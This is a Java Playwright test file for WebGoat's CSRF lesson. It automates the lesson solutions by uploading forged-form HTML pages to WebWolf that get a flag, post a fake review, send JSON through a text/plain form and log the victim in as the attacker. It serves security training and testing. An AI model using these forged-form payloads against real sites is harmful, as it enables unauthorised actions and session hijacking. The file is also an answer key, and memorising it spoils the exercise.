/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.playwright.webgoat.lessons;

import static com.microsoft.playwright.assertions.PlaywrightAssertions.assertThat;
import static org.assertj.core.api.Assertions.assertThat;

import com.microsoft.playwright.Browser;
import com.microsoft.playwright.Page;
import com.microsoft.playwright.options.FilePayload;
import java.nio.charset.StandardCharsets;
import java.util.regex.Pattern;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.owasp.webgoat.playwright.webgoat.PlaywrightTest;
import org.owasp.webgoat.playwright.webgoat.demo.Demo;
import org.owasp.webgoat.playwright.webgoat.pages.RegistrationPage;
import org.owasp.webgoat.playwright.webgoat.pages.WebGoatLoginPage;
import org.owasp.webgoat.playwright.webgoat.pages.lessons.AssignmentPage;
import org.owasp.webgoat.playwright.webwolf.pages.WebWolfLoginPage;
import org.owasp.webgoat.playwright.webgoat.helpers.Navigation;

/**
 * The attack pages are on WebWolf and the browser sends their forms to WebGoat. The last attack
 * logs in as another user, which changes the session. So this test does not use the shared users.
 */
class CSRFLessonUITest extends PlaywrightTest {

  private static final String VICTIM = Demo.isEnabled() ? Demo.USER : "victim";
  private static final String ATTACKER = "csrf-" + VICTIM;
  private static final String PASSWORD = Demo.isEnabled() ? Demo.PASSWORD : "password";

  private Page page;
  private AssignmentPage lesson;

  @BeforeEach
  void openLesson(Browser browser) {
    register(browser, ATTACKER);
    register(browser, VICTIM);
    page = newPage(browser);
    var loginPage = new WebGoatLoginPage(page);
    loginPage.open();
    loginPage.login(VICTIM, PASSWORD);
    // Logged in: the start page is a lesson, or the path picker for a user who has not picked one.
    assertThat(page.locator("#user-menu")).isVisible();
    var webWolfLoginPage = new WebWolfLoginPage(page);
    webWolfLoginPage.open();
    webWolfLoginPage.login(VICTIM, PASSWORD);
    page.waitForURL("**/home");

    lesson = new AssignmentPage(page);
    lesson.openReset("CSRF");
  }

  @AfterEach
  void noPageErrors() {
    lesson.assertNoPageErrors();
    page.context().close();
  }

  @Test
  @DisplayName("a form on another site gets the flag")
  void getFlag() {
    lesson.goToPage(3);
    lesson.field("confirmFlagVal").fill("wrong");
    submitFlag();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(3);

    var response = attack("csrf/basic-get-flag", "", "<input type='hidden' name='csrf' value='true'>");
    lesson.field("confirmFlagVal").fill(find("\"flag\"\\s*:\\s*(\\d+)", response));
    submitFlag();

    lesson.assertSolved(3);
  }

  @Test
  @DisplayName("a form on another site posts a review")
  void postReview() {
    lesson.goToPage(4);
    assertThat(lesson.getVisibleLessonPage().locator("#list .comment").first()).isVisible();
    lesson.field("reviewText").fill("A normal review");
    lesson.field("stars").fill("3");
    lesson.button("Submit review").click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(4);

    attack(
        "csrf/review",
        "",
        "<input type='hidden' name='reviewText' value='A forged review'>"
            + "<input type='hidden' name='stars' value='5'>"
            + "<input type='hidden' name='validateReq' value='2aa14227b9a13d0bede0388a7fba9aa9'>");
    lesson.refreshPage();

    assertThat(lesson.getVisibleLessonPage().locator("#list")).containsText("A forged review");
    lesson.assertSolved(4);
  }

  @Test
  @DisplayName("a plain text form on another site sends JSON")
  void sendJson() {
    lesson.goToPage(7);
    lesson.field("name").fill("WebGoat");
    lesson.field("email").fill("webgoat@webgoat.org");
    lesson.field("subject").selectOption("service");
    lesson.field("message").fill("A normal message");
    var message =
        page.waitForRequest(
            "**/csrf/feedback/message", () -> lesson.button("Send Message").click());
    assertThat(message.headerValue("content-type")).startsWith("application/json");
    assertThat(message.postData()).contains("\"message\":\"A normal message\"");
    assertThat(message.response().text()).contains("not correct");
    lesson.assertNotSolved(7);

    var response =
        attack(
            "csrf/feedback/message",
            "enctype='text/plain'",
            "<input type='hidden' value='\"}'"
                + " name='{\"name\":\"WebGoat\",\"email\":\"a@b.org\",\"content\":\"hello'>");
    assertThat(response).as("response to the attack").contains("the flag is:");
    lesson.field("confirmFlagVal").fill(find("([0-9a-f]{8}(?:-[0-9a-f]{4}){3}-[0-9a-f]{12})", response));
    submitFlag();
    assertThat(
            lesson
                .getVisibleLessonPage()
                .locator(".attack-container:has(#confirm-flag-feedback) .attack-feedback"))
        .containsText("Congratulations");

    lesson.assertSolved(7);
  }

  @Test
  @DisplayName("a form on another site logs in as the attacker")
  void logInAsAttacker() {
    lesson.goToPage(8);
    lesson.button("Solved!").click();
    assertThat(lesson.feedback()).containsText(VICTIM);
    lesson.assertNotSolved(8);

    attack(
        "login",
        "",
        "<input type='hidden' name='username' value='%s'>".formatted(ATTACKER)
            + "<input type='hidden' name='password' value='%s'>".formatted(PASSWORD));
    lesson.refreshPage();
    assertThat(lesson.currentPageLink()).hasText("8");
    lesson.button("Solved!").click();
    assertThat(lesson.feedback()).containsText("login with your normal user account");

    // The attacker solved it for the victim, who logs in again.
    page.context().clearCookies();
    Navigation.navigate(page, webGoatUrl("start.mvc?victim#lesson/CSRF.lesson/7"));
    new WebGoatLoginPage(page).login(VICTIM, PASSWORD);
    assertThat(lesson.currentPageLink()).hasText("8");
    lesson.assertSolved(8);
  }

  private void submitFlag() {
    lesson
        .getVisibleLessonPage()
        .locator("form.attack-form:has([name='confirmFlagVal']) [type=submit]")
        .click();
  }

  /** Put a page with a form on WebWolf, open it, submit the form and return the response. */
  private String attack(String path, String attributes, String fields) {
    var html =
        "<html><body><form method='POST' %s action='%s'>%s<button>Click me</button></form></body></html>"
            .formatted(attributes, webGoatUrl(path), fields);
    var name = "attack-%d.html".formatted(System.nanoTime());
    var webWolf = page.context().newPage();
    Navigation.navigate(webWolf, webWolfURL("files"));
    webWolf
        .locator("input[type=file]")
        .setInputFiles(
            new FilePayload(name, "text/html", html.getBytes(StandardCharsets.UTF_8)));
    webWolf.getByText("Upload files").click();
    assertThat(webWolf.getByText(name, new Page.GetByTextOptions().setExact(true))).isVisible();

    Navigation.navigate(webWolf, webWolfURL("files/%s/%s".formatted(VICTIM, name)));
    var response =
        webWolf.waitForNavigation(() -> webWolf.getByText("Click me").click());
    assertThat(response.ok()).as("%s %d", response.url(), response.status()).isTrue();
    var text = webWolf.locator("body").textContent();
    webWolf.close();
    return text;
  }

  private String find(String regex, String text) {
    var matcher = Pattern.compile(regex).matcher(text);
    assertThat(matcher.find()).as("%s in %s", regex, text).isTrue();
    return matcher.group(1);
  }

  private void register(Browser browser, String user) {
    var registration = newPage(browser);
    var registrationPage = new RegistrationPage(registration);
    registrationPage.open();
    registrationPage.register(user, PASSWORD);
    registration.waitForLoadState();
    registration.context().close();
  }

  private Page newPage(Browser browser) {
    return browser.newContext(new Browser.NewContextOptions().setLocale("en-US")).newPage();
  }
}
